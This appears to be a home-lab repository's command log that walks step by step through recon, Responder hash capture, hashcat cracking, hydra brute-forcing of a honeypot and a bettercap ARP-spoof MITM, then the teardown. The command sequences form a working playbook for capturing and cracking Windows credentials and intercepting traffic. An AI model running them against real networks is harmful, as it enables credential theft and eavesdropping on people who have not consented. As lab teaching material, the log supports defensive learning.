# 🕒 Command Log — the full attack chain, step by step

Every command from the lab session, in order, with **what it does** and a link to the doc that
explains it in depth. Click any phase heading to jump to the explainer.

> **Notes**
> - Times are from the original lab run (IST, UTC+5:30) to show pacing — yours will differ.
> - All IPs, usernames, hashes and passwords below are **generic placeholders**. Substitute
>   your own lab values. Nothing here is a real credential.
> - `<KALI_IP>` = attacker · `<TARGET_IP>` = Windows target · `<PHONE_IP>` = a device you own ·
>   `<HONEYPOT_IP>` = your honeypot · `<GATEWAY_IP>` = your router.

---

## Phase 0 — Orientation  ·  [setup doc →](docs/00-lab-setup.md)

| Time | Command | What it does |
|------|---------|--------------|
| 17:00 | `id` | Show current user and group memberships (checks for `sudo`, `docker`, `wireshark` access). |
| 17:00 | `ip -brief addr` / `ip route` | Show the Kali box's IP and default gateway. |
| 17:01 | `for t in nmap responder ...; do command -v $t; done` | Inventory which pentest tools are installed. |

## Phase 1 — Recon  ·  [explainer →](docs/01-recon.md)

| Time | Command | What it does |
|------|---------|--------------|
| 17:03 | `nmap -sn 192.168.1.0/24` | **Ping sweep** — list every live host on the subnet (via ARP), with MAC vendors. |
| 17:05 | `nmap -Pn -sT -p135,139,445,3389,5985 --open <TARGET_IP>` | Check the target's Windows service ports without relying on ping. |
| 17:18 | `nmap -Pn -sT -sV -p... <TARGET_IP>` | **Version scan** — fingerprint the services/banners on open ports. |
| 17:19 | `nmap -Pn -sT --top-ports 1000 <TARGET_IP>` | Scan the 1000 most common ports → result: **all `filtered`** = firewall on. |

## Phase 2 — Credential capture  ·  [explainer →](docs/02-responder-llmnr.md)

| Time | Command | What it does |
|------|---------|--------------|
| 17:27 | `sudo responder -I eth0 -wv` | Start LLMNR/NBT-NS/mDNS **poisoner** + rogue SMB/HTTP servers to capture auth. |
| 17:40 | *(on Windows)* `Win+R` → `\\fileserv` | **Trigger**: a failed name lookup makes Windows broadcast, Responder answers, Windows leaks a NetNTLMv2 hash. |
| 17:41 | `sudo cat /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt` | Read the captured hash. |
| 17:41 | `grep '^labuser::' .../SMB-NTLMv2-*.txt > hash.txt` | Save one hash line for cracking. |

## Phase 3 — Cracking  ·  [explainer →](docs/03-cracking-hashcat.md)

| Time | Command | What it does |
|------|---------|--------------|
| 17:43 | `sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz` | Unpack the `rockyou` wordlist (~14M passwords). |
| 17:44 | `hashcat -m 5600 hash.txt rockyou.txt` | **Crack** the NetNTLMv2 hash (mode 5600) → recovers the plaintext password. |

## Phase 4 — Honeypot (blue team)  ·  [explainer →](docs/04-honeypot.md)

| Time | Command | What it does |
|------|---------|--------------|
| 18:03 | `./honeypot.sh up` (or `docker run ... cowrie/cowrie`) | Start the honeypot stack (fake SSH/FTP/DB/web lures). |
| 18:03 | `nmap -Pn -sT -sV -p21,22,2222,... <HONEYPOT_IP>` | Fingerprint the honeypot — see bait banners (`vsftpd 2.3.4`, fake SSH, Redis…). |
| 18:04 | `hydra -L users.txt -P passes.txt -t 4 ssh://<HONEYPOT_IP>:2222` | **Brute-force** the fake SSH; the honeypot accepts logins on purpose. |
| 18:05 | `ssh -p 2222 root@<HONEYPOT_IP>` then `whoami; uname -a; cat /etc/passwd; wget ...` | Log in and run attacker commands inside the **fake shell** — all recorded, nothing executed. |
| 18:06 | *(parse `cowrie.json`)* | Read back the honeypot's capture: logins, commands, attacker tool fingerprints. |

## Phase 5 — Man-in-the-Middle  ·  [explainer →](docs/05-mitm-bettercap.md)

| Time | Command | What it does |
|------|---------|--------------|
| 18:20 | `sudo timeout --signal=INT 50 bettercap -iface eth0 -eval "set arp.spoof.targets <PHONE_IP>; arp.spoof on; net.sniff on"` | **Targeted ARP-spoof MITM** of one owned device; auto-restores ARP after 50s. *(First run: device idle → almost no traffic — not a failure, just nothing to see.)* |
| 18:30 | *(same, 60s, device active)* | Re-run while actively using the device → captured its **plaintext DNS** (every domain + tracker) while HTTPS content stayed encrypted. |
| 18:31 | `sed -r 's/\x1b\[[0-9;]*m//g' capture.log \| grep net.sniff.dns` | Parse the capture → reconstruct the device's browsing/app map from DNS. |
| 18:31 | `ip neigh show <PHONE_IP>` / `<GATEWAY_IP>` | Verify ARP was **restored** (victim maps to its own MAC again). |

## Phase 6 — Teardown  ·  [**safety doc →**](docs/06-teardown-and-safety.md)

| Command | What it does |
|---------|--------------|
| `sudo pkill -f "responder -I"` | Stop the Responder poisoner. |
| `sudo pkill --signal INT -f bettercap` | Stop bettercap **cleanly** so ARP is restored. |
| `cd ~/honeypot && ./honeypot.sh down` (or `docker rm -f cowrie`) | Shut down the honeypot. |
| *(on Windows)* `Set-NetFirewallProfile -All -Enabled True` ; `net user labuser /delete` | **Re-enable the firewall** and remove the weak lab user. |
| `sudo rm -f /usr/share/responder/logs/*` ; `rm -f hash.txt *.log` | Clean up captured loot. |
| `ss -tlnp` ; `pgrep -af 'responder\|bettercap'` ; `docker ps` | **Audit** that nothing is left running/exposed. |

---

➡️ Full defenses for everything above: **[docs/07-defenses.md](docs/07-defenses.md)**
